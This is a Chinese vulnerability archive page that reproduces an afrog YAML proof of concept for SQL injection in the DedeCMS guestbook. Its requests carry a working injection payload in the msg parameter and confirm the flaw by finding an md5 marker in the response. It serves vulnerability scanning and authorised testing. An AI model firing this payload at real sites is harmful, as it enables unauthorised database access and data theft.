---
title: 'dedecms-guestbook-sqli: DEDECMS Guestbook sqli'
cve: ''
severity: 高危
type: ''
vendor: dedecms
product: DEDECMS Guestbook
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dedecms-guestbook-sqli.yaml
biupoc_url: https://poc.biu.life/ti/hv1sG7riUGa5pjvmbC7fLG-Rqsdb3fOwBpHdyzX6SC2ZNP0qEigSiLB8FJY-VxBy-dR9yehIQvQvEnxP4g
references:
- https://neptliang.github.io/2020/12/24/Xray-POC/
- https://www.cnblogs.com/LittleHann/p/4521599.html
- https://github.com/advisories/GHSA-7r5m-2rp9-gxvf
- https://www.exploit-db.com/exploits/9876
- https://srcincite.io/blog/2021/09/30/chasing-a-dream-pwning-the-biggest-cms-in-china.html
- https://srpopty.github.io/2023/02/27/DedeCMS-V5.7.160-Backend-SQLi-group/
- https://www.cvedetails.com/cve/CVE-2023-27733/
- https://github.com/zhibx/fscan-Intranet
- https://blog.csdn.net/god_7z1/article/details/8180454
- https://www.gaosudu.com/2021/zhanzhang_0922/999.html
---

# dedecms-guestbook-sqli: DEDECMS Guestbook sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hv1sG7riUGa5pjvmbC7fLG-Rqsdb3fOwBpHdyzX6SC2ZNP0qEigSiLB8FJY-VxBy-dR9yehIQvQvEnxP4g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DEDECMS Guestbook
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DEDECMS Guestbook存在SQL注入漏洞，攻击者可以通过漏洞执行任意SQL语句，导致数据库信息泄露。

## PoC

```yaml
id: dedecms-guestbook-sqli

info:
  name: DEDECMS Guestbook sqli
  author: harris2015
  severity: high
  description: |-
    DEDECMS Guestbook存在SQL注入漏洞，攻击者可以通过漏洞执行任意SQL语句，导致数据库信息泄露。
  tags: dedecms,sqli
  created: 2023/08/13

set:
  r: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: GET
      path: /plus/guestbook.php
      follow_redirects: true
    expression: response.status == 200
    output:
      search: '"action=admin&id=(?P<articleid>\\d{1,20})".bsubmatch(response.body)'
      articleid: search["articleid"]
  r1:
    request:
      method: GET
      path: /plus/guestbook.php?action=admin&job=editok&id={{articleid}}&msg=',msg=@`'`,msg=(selecT md5({{r}})),email='
      follow_redirects: true
    expression: response.status == 200
  r2:
    request:
      method: GET
      path: /plus/guestbook.php
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(r))))
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_dedecms-guestbook-sqli-dedecms-guestbook-sqli.yaml`](../../pocs/2025/2025_dedecms-guestbook-sqli-dedecms-guestbook-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dedecms-guestbook-sqli.yaml
- https://neptliang.github.io/2020/12/24/Xray-POC/
- https://www.cnblogs.com/LittleHann/p/4521599.html
- https://github.com/advisories/GHSA-7r5m-2rp9-gxvf
- https://www.exploit-db.com/exploits/9876
- https://srcincite.io/blog/2021/09/30/chasing-a-dream-pwning-the-biggest-cms-in-china.html
- https://srpopty.github.io/2023/02/27/DedeCMS-V5.7.160-Backend-SQLi-group/
- https://www.cvedetails.com/cve/CVE-2023-27733/
- https://github.com/zhibx/fscan-Intranet
- https://blog.csdn.net/god_7z1/article/details/8180454
- https://www.gaosudu.com/2021/zhanzhang_0922/999.html
